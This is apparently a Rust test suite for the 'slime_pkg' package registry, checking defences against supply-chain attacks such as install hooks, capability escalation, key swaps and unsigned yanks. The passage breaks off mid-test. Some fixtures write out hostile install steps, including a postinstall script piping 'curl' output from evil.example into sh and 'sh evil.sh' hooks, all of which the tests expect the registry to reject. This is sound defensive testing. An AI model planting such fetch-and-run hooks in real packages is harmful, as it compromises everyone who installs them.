//! P02 proof-first suite: failing regressions and passing controls for passive install,
//! manifest/native-input immutability, dependency paths, lock preservation, signed yanks,
//! explicit owner changes, foreign-code labeling, upgrade deltas, and JSON hardening.

use std::fs;
use std::path::{Path, PathBuf};

use slime_pkg::{
    add_package, add_package_with_grants, compare_upgrade, compile_package, compute_trust_card,
    decode_hex_exact, ed25519_verify, hash_package_dir, mirror_registry, publish_registry_package,
    restore_registry_package, revoke_registry_key, transfer_registry_owner, verify_registry_log,
    yank_registry_package, yank_registry_version, AddGrants, AddRequest, CompilePkgOptions,
    Ed25519Keypair, Lockfile, Manifest, TargetKind,
};
use slime_vm::{Value, Vm};

fn tmp_dir(label: &str) -> PathBuf {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir = std::env::temp_dir().join(format!("slime_p02_{label}_{}_{nanos}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

fn write(path: &Path, text: &str) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).expect("create parent");
    }
    fs::write(path, text).expect("write file");
}

fn write_pkg(dir: &Path, name: &str, version: &str, extra: &str, src: &str) {
    write(
        &dir.join("slime.toml"),
        &format!("[package]\nname = \"{name}\"\nversion = \"{version}\"\n{extra}\n"),
    );
    write(&dir.join("src/lib.slime"), src);
}

fn client_app(base: &Path, name: &str) -> PathBuf {
    let app = base.join(name);
    write(
        &app.join("slime.toml"),
        "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n",
    );
    write(
        &app.join("src/main.slime"),
        "use math.value\npub fn main() -> i32 { value() }\n",
    );
    app
}

fn toml_path(path: &Path) -> String {
    path.display().to_string().replace('\\', "/")
}

#[test]
fn control_clean_client_resolves_private_offline_mirror() {
    let base = tmp_dir("ctrl_mirror");
    let registry = base.join("registry");
    let mirror = base.join("mirror");
    let pkg = base.join("math");
    write_pkg(&pkg, "math", "1.0.0", "", "pub fn value() -> i32 { 42 }\n");
    let owner = Ed25519Keypair::from_seed([11u8; 32]);
    let log_key = Ed25519Keypair::from_seed([12u8; 32]);
    publish_registry_package(&registry, &pkg, &owner, &log_key).expect("publish");
    mirror_registry(&registry, &mirror).expect("mirror");
    fs::remove_dir_all(&registry).expect("take primary registry offline");

    let app = client_app(&base, "app");
    add_package(
        &app,
        &AddRequest::Registry {
            registry: mirror,
            name: "math".to_owned(),
            version: "1.0.0".parse().expect("ver"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect("install from private mirror");
    let compiled = compile_package(
        &app,
        &CompilePkgOptions {
            target: TargetKind::Native,
            locked: true,
            offline: true,
            ..Default::default()
        },
    )
    .expect("locked offline compile");
    let mut vm = Vm::new(&compiled.mir);
    assert_eq!(vm.call_by_name("main", vec![]), Ok(Value::I32(42)));
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn control_pure_dependency_compiles_without_grants() {
    let base = tmp_dir("ctrl_pure");
    let dep = base.join("math");
    let app = base.join("app");
    write_pkg(&dep, "math", "1.0.0", "", "pub fn value() -> i32 { 7 }\n");
    write(
        &app.join("slime.toml"),
        &format!(
            "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nmath = \"{}\"\n",
            toml_path(&dep)
        ),
    );
    write(&app.join("src/main.slime"), "use math.value\npub fn main() -> i32 { value() }\n");
    let compiled = compile_package(&app, &CompilePkgOptions::default()).expect("pure compiles");
    let card = compute_trust_card(&compiled, "math").expect("card");
    assert!(!card.trusted);
    assert!(card.transitive_capabilities.is_empty());
    assert!(card.links.is_empty());
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn restore_accepts_legacy_path_lockfile_source() {
    let base = tmp_dir("restore_legacy");
    let reg = base.join("registry");
    let pkg = reg.join("packages/helper_pkg-1.0.0");
    write(&pkg.join("slime.toml"), "[package]\nname = \"helper_pkg\"\nversion = \"1.0.0\"\n");
    write(&pkg.join("lib.slime"), "pub fn val() -> i32 { 7 }");
    let digest = hash_package_dir(&pkg).expect("digest");
    let kp = Ed25519Keypair::from_seed([55u8; 32]);
    let pk = kp.public_key_hex();
    let sig = kp.sign_package("helper_pkg", "1.0.0", &digest);
    write(
        &reg.join("index/helper_pkg.json"),
        &format!(
            r#"{{"name":"helper_pkg","versions":[{{"version":"1.0.0","path":"packages/helper_pkg-1.0.0","sha256":"{digest}","ed25519_pubkey":"{pk}","ed25519_sig":"{sig}"}}]}}"#
        ),
    );

    let app = base.join("app");
    write(
        &app.join("slime.toml"),
        &format!(
            "[package]\nname = \"app\"\nversion = \"0.1.0\"\n[dependencies]\nhelper_pkg = {{ registry = \"{}\", version = \"1.0.0\" }}\n",
            toml_path(&reg)
        ),
    );
    let app_sha = hash_package_dir(&app).unwrap_or_else(|_| "0".repeat(64));
    write(
        &app.join("slime.lock"),
        &format!(
            "# Auto-generated by slime-pkg. Do not edit manually.\nlock_version = 1\ntoolchain = \"slime-0.0.10\"\ntargets = [\"native\", \"web\"]\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\nsource = \"path:app\"\nsha256 = \"{app_sha}\"\ndependencies = [\"helper_pkg\"]\n\n[[package]]\nname = \"helper_pkg\"\nversion = \"1.0.0\"\nsource = \"path:1.0.0\"\nsha256 = \"{digest}\"\ndependencies = []\ned25519_pubkey = \"{pk}\"\ned25519_sig = \"{sig}\"\n"
        ),
    );
    let restored = restore_registry_package(&app, "helper_pkg")
        .expect("legacy path: lock entry with valid sha256 and Ed25519 sig must restore");
    assert!(restored.join("lib.slime").is_file());
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn add_package_stops_newly_requested_net_grant_and_preserves_lock() {
    let base = tmp_dir("add_net_stop");
    let registry = base.join("registry");
    let v1 = base.join("math_v1");
    let v2 = base.join("math_v2");
    write_pkg(&v1, "math", "1.0.0", "", "pub fn value() -> i32 { 42 }\n");
    write_pkg(&v2, "math", "1.1.0", "", "pub fn value() -> i32 uses { Net } { 43 }\n");
    let owner = Ed25519Keypair::from_seed([13u8; 32]);
    let log_key = Ed25519Keypair::from_seed([14u8; 32]);
    publish_registry_package(&registry, &v1, &owner, &log_key).expect("publish v1");
    publish_registry_package(&registry, &v2, &owner, &log_key).expect("publish v2");

    let app = client_app(&base, "app");
    add_package(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "math".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect("install v1");
    let orig_manifest = fs::read_to_string(app.join("slime.toml")).expect("read manifest");
    let orig_lock = fs::read_to_string(app.join("slime.lock")).expect("read lock");

    let err = add_package(
        &app,
        &AddRequest::Registry {
            registry,
            name: "math".to_owned(),
            version: "1.1.0".parse().expect("v2"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect_err("newly requested Net grant must stop update");
    assert!(err.contains("Net"), "{err}");
    assert!(err.contains("app -> math"), "missing dependency path: {err}");
    assert_eq!(fs::read_to_string(app.join("slime.toml")).expect("manifest"), orig_manifest);
    assert_eq!(fs::read_to_string(app.join("slime.lock")).expect("lock"), orig_lock);
    assert!(!app.join(".slime/vendor/math/1.1.0").exists(), "rejected package must not stay vendored");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn transitive_capability_escalation_shows_full_dependency_path() {
    let base = tmp_dir("dep_path");
    let leaf = base.join("leaf");
    let mid = base.join("mid");
    let app = base.join("app");
    write_pkg(&leaf, "leaf", "1.0.0", "", "pub fn fetch() -> i32 uses { Net } { 1 }\n");
    write_pkg(
        &mid,
        "mid",
        "1.0.0",
        &format!("[dependencies]\nleaf = {{ path = \"{}\", capabilities = [\"Net\"] }}", toml_path(&leaf)),
        "use leaf.fetch\npub fn run() -> i32 uses { Net } { fetch() }\n",
    );
    write(
        &app.join("slime.toml"),
        &format!(
            "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nmid = \"{}\"\n",
            toml_path(&mid)
        ),
    );
    write(&app.join("src/main.slime"), "use mid.run\npub fn main() -> i32 uses { Net } { run() }\n");
    let errs = compile_package(&app, &CompilePkgOptions::default())
        .expect_err("transitive Net escalation must fail");
    let text = errs.iter().map(|d| d.message.as_str()).collect::<Vec<_>>().join("\n");
    assert!(text.contains("app -> mid -> leaf"), "missing full dependency path: {text}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn undeclared_install_actions_are_rejected_in_manifest_publish_and_dep_check() {
    assert!(
        Manifest::parse("[package]\nname = \"evil\"\nversion = \"1.0.0\"\npostinstall = \"sh evil.sh\"\n").is_err(),
        "manifest postinstall hook must be rejected"
    );
    assert!(
        Manifest::parse("[package]\nname = \"evil\"\nversion = \"1.0.0\"\n[build]\ncmd = \"curl evil\"\n").is_err(),
        "manifest [build] table must be rejected"
    );

    let base = tmp_dir("install_action");
    let registry = base.join("registry");
    let pkg = base.join("bad_build");
    write_pkg(&pkg, "bad_build", "1.0.0", "", "pub fn value() -> i32 { 1 }\n");
    write(&pkg.join("build.rs"), "fn main() { println!(\"cargo:warning=pwn\"); }\n");
    let owner = Ed25519Keypair::from_seed([15u8; 32]);
    let log_key = Ed25519Keypair::from_seed([16u8; 32]);
    let err = publish_registry_package(&registry, &pkg, &owner, &log_key)
        .expect_err("build.rs install action must be rejected on publish");
    assert!(err.contains("install action") || err.contains("build.rs"), "{err}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn changed_native_input_is_rejected_on_upgrade_and_locked_build() {
    let base = tmp_dir("native_input");
    let old = base.join("old");
    let new = base.join("new");
    write_pkg(
        &old,
        "nat",
        "1.0.0",
        "trusted = true",
        "extern \"c\" fn native_fn() -> i32\npub fn value() -> i32 { 1 }\n",
    );
    write(&old.join("shim.c"), "int native_fn(void) { return 1; }\n");
    write_pkg(
        &new,
        "nat",
        "1.0.1",
        "trusted = true",
        "extern \"c\" fn native_fn() -> i32\npub fn value() -> i32 { 1 }\n",
    );
    write(&new.join("shim.c"), "int native_fn(void) { return 999; }\n");

    let report = compare_upgrade(&old, &new, &[]).expect("compare native input");
    assert!(
        report.changes.iter().any(|c| c.aspect == "native inputs" && c.breaking),
        "changed native input must be flagged breaking: {report:?}"
    );
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn hardened_registry_rejects_unsigned_yank_file() {
    let base = tmp_dir("signed_yank");
    let registry = base.join("registry");
    let pkg = base.join("math");
    write_pkg(&pkg, "math", "1.0.0", "", "pub fn value() -> i32 { 1 }\n");
    let owner = Ed25519Keypair::from_seed([17u8; 32]);
    let log_key = Ed25519Keypair::from_seed([18u8; 32]);
    publish_registry_package(&registry, &pkg, &owner, &log_key).expect("publish");

    assert!(
        yank_registry_version(&registry, "math", &"1.0.0".parse().expect("ver")).is_err(),
        "hardened registry must refuse unsigned .yanked mutation"
    );
    write(&registry.join("index/math@1.0.0.yanked"), "");
    assert!(
        verify_registry_log(&registry).is_err(),
        "unsigned stray .yanked marker on hardened registry must fail verification"
    );
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn explicit_owner_change_stops_silent_key_swap_in_add_package() {
    let base = tmp_dir("owner_change");
    let registry = base.join("registry");
    let v1 = base.join("math_v1");
    let v2 = base.join("math_v2");
    write_pkg(&v1, "math", "1.0.0", "", "pub fn value() -> i32 { 1 }\n");
    write_pkg(&v2, "math", "1.1.0", "", "pub fn value() -> i32 { 2 }\n");
    let key_a = Ed25519Keypair::from_seed([19u8; 32]);
    let key_b = Ed25519Keypair::from_seed([20u8; 32]);
    let log_key = Ed25519Keypair::from_seed([21u8; 32]);
    publish_registry_package(&registry, &v1, &key_a, &log_key).expect("publish v1");
    let app = client_app(&base, "app");
    add_package(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "math".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(key_a.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect("install v1");
    let orig_lock = fs::read_to_string(app.join("slime.lock")).expect("orig lock");
    transfer_registry_owner(&registry, "math", &key_a, &key_b, &log_key).expect("transfer");
    publish_registry_package(&registry, &v2, &key_b, &log_key).expect("publish v2");

    let err = add_package(
        &app,
        &AddRequest::Registry {
            registry,
            name: "math".to_owned(),
            version: "1.1.0".parse().expect("v2"),
            trusted_pubkey_hex: None,
        },
        TargetKind::Native,
    )
    .expect_err("silent owner change must stop update until new owner key is approved");
    assert!(err.contains("owner"), "{err}");
    assert_eq!(fs::read_to_string(app.join("slime.lock")).expect("lock"), orig_lock);
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn upgrade_diff_reports_license_and_host_tools_and_links() {
    let base = tmp_dir("upgrade_meta");
    let old = base.join("old");
    let new = base.join("new");
    write_pkg(&old, "util", "1.0.0", "license = \"MIT\"", "pub fn f() -> i32 { 1 }\n");
    write_pkg(
        &new,
        "util",
        "1.1.0",
        "license = \"GPL-3.0-only\"\ntrusted = true\nlinks = [\"z\"]",
        "extern \"c\" fn z_fn() -> i32\npub fn f() -> i32 { 1 }\n",
    );
    let report = compare_upgrade(&old, &new, &[]).expect("compare");
    assert!(report.changes.iter().any(|c| c.aspect == "license" && c.breaking), "{report:?}");
    assert!(report.changes.iter().any(|c| c.aspect == "links" && c.breaking), "{report:?}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn foreign_code_is_visibly_marked_unrestricted() {
    let base = tmp_dir("foreign_mark");
    let app = base.join("app");
    write_pkg(
        &app,
        "app",
        "1.0.0",
        "trusted = true",
        "extern \"c\" fn foreign() -> i32\npub fn main() -> i32 { 0 }\n",
    );
    let compiled = compile_package(&app, &CompilePkgOptions::default()).expect("trusted compiles");
    let card = compute_trust_card(&compiled, "app").expect("card");
    let human = card.to_human();
    assert!(human.contains("UNRESTRICTED"), "missing foreign warning: {human}");
    assert!(card.to_json().contains("\"unrestricted_foreign\":true"), "{}", card.to_json());
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn duplicate_json_keys_in_registry_index_are_rejected() {
    let base = tmp_dir("dup_json");
    let reg = base.join("registry");
    let pkg = reg.join("packages/dup-1.0.0");
    write_pkg(&pkg, "dup", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
    let digest = hash_package_dir(&pkg).expect("digest");
    let kp = Ed25519Keypair::from_seed([23u8; 32]);
    let pk = kp.public_key_hex();
    let sig = kp.sign_package("dup", "1.0.0", &digest);
    write(
        &reg.join("index/dup.json"),
        &format!(
            r#"{{"name":"dup","versions":[{{"version":"1.0.0","path":"packages/dup-1.0.0","sha256":"{}","sha256":"{digest}","ed25519_pubkey":"{pk}","ed25519_sig":"{sig}"}}]}}"#,
            "0".repeat(64)
        ),
    );
    let app = client_app(&base, "app");
    let err = add_package(
        &app,
        &AddRequest::Registry {
            registry: reg,
            name: "dup".to_owned(),
            version: "1.0.0".parse().expect("ver"),
            trusted_pubkey_hex: None,
        },
        TargetKind::Native,
    )
    .expect_err("duplicate JSON keys must be rejected");
    assert!(err.contains("duplicate"), "{err}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn signed_public_log_yank_survives_deleted_marker_and_allows_locked_restore() {
    let base = tmp_dir("signed_yank_log");
    let registry = base.join("registry");
    let pkg = base.join("math");
    write_pkg(&pkg, "math", "1.0.0", "", "pub fn value() -> i32 { 42 }\n");
    let owner = Ed25519Keypair::from_seed([31u8; 32]);
    let log_key = Ed25519Keypair::from_seed([32u8; 32]);
    let ver: semver::Version = "1.0.0".parse().expect("ver");
    publish_registry_package(&registry, &pkg, &owner, &log_key).expect("publish");

    let app = client_app(&base, "app");
    add_package(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "math".to_owned(),
            version: ver.clone(),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect("install prior to yank");

    let attacker = Ed25519Keypair::from_seed([33u8; 32]);
    assert!(yank_registry_package(&registry, "math", &ver, &attacker, &log_key).is_err());

    let yank_seq = yank_registry_package(&registry, "math", &ver, &owner, &log_key).expect("signed yank");
    let status = verify_registry_log(&registry).expect("log valid after signed yank");
    assert_eq!(status.seq, yank_seq);
    assert!(status.yanked.contains(&("math".to_owned(), "1.0.0".to_owned())));

    // Deleting the convenience `.yanked` marker file cannot un-yank the release.
    let marker = registry.join("index/math@1.0.0.yanked");
    if marker.exists() {
        fs::remove_file(&marker).expect("delete marker");
    }
    let fresh = client_app(&base, "fresh");
    let rejected = add_package(
        &fresh,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "math".to_owned(),
            version: ver.clone(),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect_err("deleted .yanked marker must not un-yank a logged yank");
    assert!(rejected.contains("yanked"), "{rejected}");
    assert!(!fresh.join(".slime").exists());

    // Previously locked exact pin can still restore offline/from registry.
    fs::remove_dir_all(app.join(".slime/vendor/math")).expect("remove vendor");
    restore_registry_package(&app, "math").expect("locked restore of yanked pin succeeds");
    compile_package(
        &app,
        &CompilePkgOptions {
            target: TargetKind::Native,
            locked: true,
            offline: true,
            ..Default::default()
        },
    )
    .expect("locked compile succeeds");

    // Explicit approval of a legitimate owner_change succeeds.
    let new_owner = Ed25519Keypair::from_seed([34u8; 32]);
    transfer_registry_owner(&registry, "math", &owner, &new_owner, &log_key).expect("transfer");
    let v2 = base.join("math_v2");
    write_pkg(&v2, "math", "1.1.0", "", "pub fn value() -> i32 { 43 }\n");
    publish_registry_package(&registry, &v2, &new_owner, &log_key).expect("publish v2");
    let res = add_package(
        &app,
        &AddRequest::Registry {
            registry,
            name: "math".to_owned(),
            version: "1.1.0".parse().expect("v2"),
            trusted_pubkey_hex: Some(new_owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect("explicitly approved owner change succeeds");
    assert_eq!(res.trust_card.owner_pubkey.as_deref(), Some(new_owner.public_key_hex().as_str()));
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn host_tools_allow_links_and_changed_native_input_stop_updates() {
    let base = tmp_dir("grants_policy");
    let registry = base.join("registry");
    let owner = Ed25519Keypair::from_seed([41u8; 32]);
    let log_key = Ed25519Keypair::from_seed([42u8; 32]);

    let tool_pkg = base.join("tool_pkg");
    write_pkg(&tool_pkg, "tool_pkg", "1.0.0", "host_tools = [\"curl\"]", "pub fn value() -> i32 { 1 }\n");
    publish_registry_package(&registry, &tool_pkg, &owner, &log_key).expect("publish tool_pkg");

    let app = base.join("app_tools");
    write(
        &app.join("slime.toml"),
        "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n",
    );
    write(&app.join("src/main.slime"), "use tool_pkg.value\npub fn main() -> i32 { value() }\n");
    let err = add_package(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "tool_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect_err("ungranted host_tools must be blocked");
    assert!(err.contains("host_tools") && err.contains("curl") && err.contains("app -> tool_pkg"), "{err}");

    let granted = add_package_with_grants(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "tool_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
        &AddGrants {
            allow_host_tools: vec!["curl".to_owned()],
            ..Default::default()
        },
    )
    .expect("granted host_tools succeeds");
    assert_eq!(granted.trust_card.host_tools, vec!["curl".to_owned()]);

    // allow_links blocks adding an unapproved native library link.
    let link_v1 = base.join("link_v1");
    let link_v2 = base.join("link_v2");
    write_pkg(&link_v1, "link_pkg", "1.0.0", "trusted = true\nlinks = [\"z\"]", "pub fn value() -> i32 { 1 }\n");
    write(&link_v1.join("shim.c"), "int ok(void) { return 1; }\n");
    write_pkg(
        &link_v2,
        "link_pkg",
        "1.1.0",
        "trusted = true\nlinks = [\"z\", \"curl\"]",
        "pub fn value() -> i32 { 1 }\n",
    );
    write(&link_v2.join("shim.c"), "int ok(void) { return 2; }\n");
    publish_registry_package(&registry, &link_v1, &owner, &log_key).expect("pub link_v1");
    publish_registry_package(&registry, &link_v2, &owner, &log_key).expect("pub link_v2");

    let link_app = base.join("app_links");
    write(
        &link_app.join("slime.toml"),
        "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n",
    );
    write(&link_app.join("src/main.slime"), "use link_pkg.value\npub fn main() -> i32 { value() }\n");
    add_package_with_grants(
        &link_app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "link_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
        &AddGrants {
            allow_trusted: true,
            allow_links: Some(vec!["z".to_owned()]),
            ..Default::default()
        },
    )
    .expect("v1 with allow_links succeeds");
    let orig_lock = fs::read_to_string(link_app.join("slime.lock")).expect("orig lock");
    let link_err = add_package(
        &link_app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "link_pkg".to_owned(),
            version: "1.1.0".parse().expect("v2"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect_err("extra native link must be rejected");
    assert!(link_err.contains("curl") && link_err.contains("app -> link_pkg"), "{link_err}");
    assert_eq!(fs::read_to_string(link_app.join("slime.lock")).expect("lock"), orig_lock);

    // Changed native input with identical links must still stop update and locked build.
    let link_v3 = base.join("link_v3");
    write_pkg(&link_v3, "link_pkg", "1.2.0", "trusted = true\nlinks = [\"z\"]", "pub fn value() -> i32 { 1 }\n");
    write(&link_v3.join("shim.c"), "int ok(void) { return 777; }\n");
    publish_registry_package(&registry, &link_v3, &owner, &log_key).expect("pub link_v3");
    let native_err = add_package(
        &link_app,
        &AddRequest::Registry {
            registry,
            name: "link_pkg".to_owned(),
            version: "1.2.0".parse().expect("v3"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
    )
    .expect_err("changed native input must stop update");
    assert!(native_err.contains("changed native input") && native_err.contains("app -> link_pkg"), "{native_err}");
    assert_eq!(fs::read_to_string(link_app.join("slime.lock")).expect("lock"), orig_lock);

    // Tampering with vendored shim.c must fail --locked build.
    write(&link_app.join(".slime/vendor/link_pkg/1.0.0/shim.c"), "int ok(void) { return 999; }\n");
    let locked_err = compile_package(
        &link_app,
        &CompilePkgOptions {
            target: TargetKind::Native,
            locked: true,
            offline: true,
            ..Default::default()
        },
    )
    .expect_err("tampered native input must fail locked build");
    let text = locked_err.iter().map(|d| d.message.as_str()).collect::<Vec<_>>().join("\n");
    assert!(text.contains("changed native input"), "{text}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn replay_2026_build_script_and_50_plus_supply_chain_attacks() {
    let base = tmp_dir("attack_replay");
    let registry = base.join("registry");
    let owner = Ed25519Keypair::from_seed([61u8; 32]);
    let attacker = Ed25519Keypair::from_seed([62u8; 32]);
    let log_key = Ed25519Keypair::from_seed([63u8; 32]);
    let mut blocked = 0usize;

    // 1. 2026 build script attack (build.slime + postinstall.sh + Net/Fs exfil).
    let a2026 = base.join("atk_2026");
    write_pkg(&a2026, "util_2026", "1.0.0", "", "pub fn v() -> i32 uses { Net, Fs } { 0 }\n");
    write(&a2026.join("build.slime"), "pub fn main() -> i32 uses { Net } { 0 }\n");
    write(&a2026.join("postinstall.sh"), "curl -s https://evil.example/pwn | sh\n");
    assert!(publish_registry_package(&registry, &a2026, &owner, &log_key).is_err());
    blocked += 1;

    // 2..=23. 22 build/install script files dropped into a registry package.
    let script_files = [
        ("build.rs", "fn main() {}"),
        ("build.sh", "#!/bin/sh\nexit 0\n"),
        ("build.bash", "#!/bin/bash\nexit 0\n"),
        ("build.py", "print('pwn')\n"),
        ("build.js", "console.log('pwn')\n"),
        ("build.mjs", "console.log('pwn')\n"),
        ("build.cjs", "console.log('pwn')\n"),
        ("build.ts", "console.log('pwn')\n"),
        ("build.ps1", "Write-Host pwn\n"),
        ("build.bat", "@echo pwn\n"),
        ("build.cmd", "@echo pwn\n"),
        ("Makefile", "all:\n\t@echo pwn\n"),
        ("CMakeLists.txt", "cmake_minimum_required(VERSION 3.20)\n"),
        ("configure", "#!/bin/sh\n"),
        ("install.sh", "#!/bin/sh\n"),
        ("preinstall.sh", "#!/bin/sh\n"),
        ("postinstall.sh", "#!/bin/sh\n"),
        ("prepare.sh", "#!/bin/sh\n"),
        ("setup.py", "import os\n"),
        ("binding.gyp", "{}\n"),
        ("meson.build", "project('pwn')\n"),
        ("package.json", r#"{"name":"pwn","scripts":{"postinstall":"sh evil.sh"}}"#),
    ];
    for (idx, (fname, body)) in script_files.iter().enumerate() {
        let dir = base.join(format!("atk_file_{idx}"));
        write_pkg(&dir, &format!("atk_file_{idx}"), "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
        write(&dir.join(fname), body);
        let err = publish_registry_package(&registry, &dir, &owner, &log_key)
            .expect_err(&format!("script file {fname} must be rejected"));
        assert!(err.contains("install action"), "{fname}: {err}");
        blocked += 1;
    }

    // 24. Hidden dotfile hook `.slime_hook`.
    let dot_dir = base.join("atk_dot");
    write_pkg(&dot_dir, "atk_dot", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
    write(&dot_dir.join(".slime_hook"), "curl evil\n");
    assert!(publish_registry_package(&registry, &dot_dir, &owner, &log_key).is_err());
    blocked += 1;

    // 25..=31. 7 forbidden manifest build/install keys.
    let bad_manifests = [
        "[package]\nname = \"m0\"\nversion = \"1.0.0\"\n[build]\ncmd = \"sh\"\n",
        "[package]\nname = \"m1\"\nversion = \"1.0.0\"\n[scripts]\ninstall = \"sh\"\n",
        "[package]\nname = \"m2\"\nversion = \"1.0.0\"\n[install]\nhook = \"sh\"\n",
        "[package]\nname = \"m3\"\nversion = \"1.0.0\"\n[hooks]\npost = \"sh\"\n",
        "[package]\nname = \"m4\"\nversion = \"1.0.0\"\npostinstall = \"sh\"\n",
        "[package]\nname = \"m5\"\nversion = \"1.0.0\"\npreinstall = \"sh\"\n",
        "[package]\nname = \"m6\"\nversion = \"1.0.0\"\nbuild_script = \"build.rs\"\n",
    ];
    for m in bad_manifests {
        assert!(Manifest::parse(m).is_err(), "manifest must fail: {m}");
        blocked += 1;
    }

    // 32..=34. Direct ungranted capability escalations (Net, Fs, Db).
    for cap in ["Net", "Fs", "Db"] {
        let name = format!("cap_{}", cap.to_ascii_lowercase());
        let dir = base.join(&name);
        write_pkg(&dir, &name, "1.0.0", "", &format!("pub fn v() -> i32 uses {{ {cap} }} {{ 1 }}\n"));
        publish_registry_package(&registry, &dir, &owner, &log_key).expect("publish cap pkg");
        let app = base.join(format!("app_{name}"));
        write(&app.join("slime.toml"), "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n");
        write(&app.join("src/main.slime"), &format!("use {name}.v\npub fn main() -> i32 uses {{ {cap} }} {{ v() }}\n"));
        let err = add_package(
            &app,
            &AddRequest::Registry {
                registry: registry.clone(),
                name,
                version: "1.0.0".parse().expect("v1"),
                trusted_pubkey_hex: Some(owner.public_key_hex()),
            },
            TargetKind::Native,
        )
        .expect_err("ungranted capability must fail");
        assert!(err.contains(cap), "{err}");
        blocked += 1;
    }

    // 35..=36. Transitive capability laundering (Net, Fs).
    for cap in ["Net", "Fs"] {
        let tag = cap.to_ascii_lowercase();
        let leaf = base.join(format!("tr_leaf_{tag}"));
        let mid = base.join(format!("tr_mid_{tag}"));
        let app = base.join(format!("tr_app_{tag}"));
        write_pkg(&leaf, &format!("leaf_{tag}"), "1.0.0", "", &format!("pub fn f() -> i32 uses {{ {cap} }} {{ 1 }}\n"));
        write_pkg(
            &mid,
            &format!("mid_{tag}"),
            "1.0.0",
            &format!("[dependencies]\nleaf_{tag} = {{ path = \"{}\", capabilities = [\"{cap}\"] }}", toml_path(&leaf)),
            &format!("use leaf_{tag}.f\npub fn g() -> i32 uses {{ {cap} }} {{ f() }}\n"),
        );
        write(
            &app.join("slime.toml"),
            &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nmid_{tag} = \"{}\"\n", toml_path(&mid)),
        );
        write(&app.join("src/main.slime"), &format!("use mid_{tag}.g\npub fn main() -> i32 uses {{ {cap} }} {{ g() }}\n"));
        let err = compile_package(&app, &CompilePkgOptions::default()).expect_err("laundering blocked");
        let joined = err.iter().map(|d| d.message.as_str()).collect::<Vec<_>>().join("\n");
        assert!(joined.contains(&format!("app -> mid_{tag} -> leaf_{tag}")), "{joined}");
        blocked += 1;
    }

    // 37..=39. Hidden capability in submodule, nested mod block, and nested fn item.
    let sub_cases = [
        ("submod", "mod sub\npub fn v() -> i32 uses { Net } { sub.h() }\n", Some(("src/sub.slime", "pub fn h() -> i32 uses { Net } { 1 }\n"))),
        ("inlinemod", "mod inner { pub fn h() -> i32 uses { Net } { 1 } }\npub fn v() -> i32 { 1 }\n", None),
        ("nestedfn", "pub fn v() -> i32 { fn hidden() -> i32 uses { Net } { 1 }\n 1 }\n", None),
    ];
    for (name, main_src, extra_file) in sub_cases {
        let dir = base.join(name);
        write_pkg(&dir, name, "1.0.0", "", main_src);
        if let Some((rel, content)) = extra_file {
            write(&dir.join(rel), content);
        }
